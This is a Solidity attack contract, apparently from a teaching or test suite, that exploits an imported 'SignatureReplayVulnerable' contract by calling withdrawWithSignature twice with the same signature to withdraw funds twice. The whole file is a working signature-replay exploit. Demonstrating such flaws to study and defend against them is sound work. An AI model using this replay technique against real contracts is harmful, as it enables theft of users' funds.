// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../vulnerable/SignatureReplayVulnerable.sol";

contract SignatureReplayAttack {
    SignatureReplayVulnerable public target;

    constructor(address _target) {
        target = SignatureReplayVulnerable(_target);
    }

    // Replay the same valid signature multiple times.
    function attack(
        address _user,
        uint256 _amount,
        bytes32 _messageHash,
        bytes memory _signature
    ) external {
        target.withdrawWithSignature(
            _user,
            _amount,
            _messageHash,
            _signature
        );

        // Replay the exact same signature.
        target.withdrawWithSignature(
            _user,
            _amount,
            _messageHash,
            _signature
        );
    }

    function getBalance() external view returns (uint256) {
        return address(this).balance;
    }

    receive() external payable {}
}
